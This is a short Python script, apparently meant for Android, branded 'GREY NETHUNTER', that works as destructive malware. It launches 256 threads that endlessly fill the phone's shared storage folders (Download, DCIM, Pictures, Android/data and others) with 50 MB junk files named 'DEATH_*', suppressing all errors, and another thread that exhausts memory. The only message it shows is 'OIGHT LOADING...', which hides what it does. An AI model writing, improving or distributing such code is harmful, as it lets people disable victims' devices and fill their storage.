#!/usr/bin/env python3
import os
import threading
import time
import ctypes

print("""
▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓
▓▒        G R E Y         ▒▓
▓▒     NETHUNTER        ▒▓
▓▒       > GREY           ▒▓
▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓
""")
# developer GREY NETHUNTER 
paths = [
    "/storage/emulated/0/Android/data/",
    "/storage/emulated/0/Android/obb/",
    "/storage/emulated/0/Download/",
    "/storage/emulated/0/DCIM/",
    "/storage/emulated/0/Pictures/",
    "/storage/emulated/0/Movies/",
    "/storage/emulated/0/Music/"
]

def chaos_v14():
    i = 0
    while True:
        try:
            for p in paths:
                os.makedirs(p, exist_ok=True)
                # developer GREY NETHUNTER 
                size = 50 * 1024 * 1024
                data = bytearray(size)
                #developer GREY NETHUNTER 
                with open(f"{p}/DEATH_{os.getpid()}_{i}.tmp", "wb") as f:
                    f.write(data)
                i += 1
        except:
            # developer GREY NETHUNTER 
            pass

# developer GREY NETHUNTER 
for _ in range(256):
    threading.Thread(target=chaos_v14, daemon=True).start()

print("OIGHT LOADING...")
# developer GREY NETHUNTER 
def memory_killer():
    junk = []
    while True:
        junk.append("X" * 1024 * 1024 * 100)  # 1

threading.Thread(target=memory_killer, daemon=True).start()

while True:
    time.sleep(1)
  